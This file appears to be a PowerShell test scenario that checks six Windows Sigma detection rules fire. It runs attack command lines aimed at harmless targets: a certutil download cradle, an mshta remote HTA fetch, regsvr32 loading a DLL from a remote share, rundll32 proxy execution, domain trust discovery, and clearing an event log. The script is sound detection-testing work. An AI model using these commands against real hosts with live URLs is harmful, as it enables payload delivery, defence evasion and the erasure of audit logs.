<#
.SYNOPSIS
    Scenario for six Windows Sigma rules that had none: LOLBin proxy execution, a certutil
    download, domain trust discovery and an event log clear.

.DESCRIPTION
    Assertion for "each of these Sigma rules fires on the command line it describes, live on
    Windows": every command below is the one an intrusion runs, aimed at something that cannot
    answer, so nothing is fetched, registered or run from outside.

      nltest_domain_trust_discovery (T1482)  nltest /domain_trusts, on a host in no domain
      certutil_download (T1105)              certutil -urlcache from a closed local port
      mshta_remote_payload (T1218.005)       mshta of an HTA URL on a closed local port
      regsvr32_remote_share (T1218.010)      regsvr32 /s of a DLL on a share that does not exist
      lolbas_rundll32 (T1218.011)            rundll32 shell32.dll,ShellExec_RunDLL hostname.exe
      eventlog_cleared (T1070.001)           wevtutil cl of an event log this script creates

    The cleared log is one of the scenario's own, created and removed here: no record of the
    host is lost. Windows still reports the clear (System event 104), which the agent's own
    log-clear rules read as well as the Sigma rule.

.NOTES
    Usage:
        1) terminal A (as Administrator, in the agent checkout):
             target\release\agent.exe run
        2) terminal B, in this repository (as Administrator):
             powershell -ExecutionPolicy Bypass -File scenarios\windows\sigma-lolbins.ps1
        3) expected: one Sigma alert per command above, plus the agent's own T1070.001 alerts
           for the clear (see the sidecar).

    Microsoft Defender may refuse to start a tool (certutil's URL cache is a known download
    cradle). A refused start is still a process creation the agent reports, command line
    included, so the alert is the same.

    Not covered: wmic_remote_process_inline_password (wmic.exe is no longer installed on
    Windows 11 24H2 and later), and the rules that need a third-party tool, a web or Office
    parent, or a second host.

.LINK
    ATT&CK T1218 -- https://attack.mitre.org/techniques/T1218/
#>
[CmdletBinding()]
param()

$ErrorActionPreference = "Stop"
. (Join-Path $PSScriptRoot "common.ps1")
Set-StrictMode -Version Latest

Assert-Administrator "Run this scenario from an elevated PowerShell."

# Port 9 (discard) is closed on the lab host: every fetch below is refused at once.
$ClosedUrl = "http://127.0.0.1:9/synthaea-scenario"
$ScenarioLog = "SynthaeaScenario"
# mshta waits on its window when the fetch fails; it is stopped after this long.
$MshtaSeconds = 3

function Invoke-Attempt {
    param([Parameter(Mandatory)][string]$Rule, [Parameter(Mandatory)][string]$FilePath, [string[]]$Arguments = @())
    $exit = Invoke-NativeAttempt $FilePath $Arguments
    $outcome = if ($exit -eq $StartRefused) { "start refused" } else { "exit code $exit" }
    Write-Host "  ${Rule}: $FilePath $($Arguments -join ' ') ($outcome)"
}

# Defender refuses mshta's start too since signatures 1.465.17.0 (Windows 11 lab, 2026-12-09):
# Start-Process then throws "Access is denied", which ended the scenario before regsvr32.
function Invoke-Mshta {
    try {
        $mshta = Start-Process -FilePath mshta.exe -ArgumentList "$ClosedUrl/payload.hta" -PassThru
    }
    catch [System.InvalidOperationException] {
        Write-Host "  mshta_remote_payload: mshta.exe $ClosedUrl/payload.hta (start refused)"
        return
    }
    if (-not $mshta.WaitForExit($MshtaSeconds * 1000)) { Stop-Process -Id $mshta.Id -Force }
    Write-Host "  mshta_remote_payload: mshta.exe $ClosedUrl/payload.hta (stopped)"
}

function Invoke-EventLogClear {
    New-EventLog -LogName $ScenarioLog -Source $ScenarioLog
    try {
        Write-EventLog -LogName $ScenarioLog -Source $ScenarioLog -EventId 1 -Message "synthaea scenario record"
        Invoke-Native wevtutil.exe @("cl", $ScenarioLog)
        Write-Host "  eventlog_cleared: wevtutil.exe cl $ScenarioLog"
    }
    finally {
        Remove-EventLog -LogName $ScenarioLog
    }
}

$WorkDir = Join-Path $env:TEMP ("synthaea-scenario-lolbins-" + [guid]::NewGuid().ToString("N"))
New-Item -ItemType Directory -Path $WorkDir | Out-Null
try {
    Invoke-Attempt "nltest_domain_trust_discovery" nltest.exe @("/domain_trusts")
    Invoke-Attempt "certutil_download" certutil.exe @("-urlcache", "-f", "$ClosedUrl/payload.txt", (Join-Path $WorkDir "payload.txt"))
    Invoke-Mshta
    Invoke-Attempt "regsvr32_remote_share" regsvr32.exe @("/s", "\\127.0.0.1\synthaea-scenario-absent\payload.dll")
    Invoke-Attempt "lolbas_rundll32" rundll32.exe @("shell32.dll,ShellExec_RunDLL", "hostname.exe")
    Invoke-EventLogClear
}
finally {
    Remove-Item -LiteralPath $WorkDir -Recurse -Force -ErrorAction SilentlyContinue
}

Write-Host ""
Write-Host "Done. Check the agent terminal: one Sigma alert per command above."
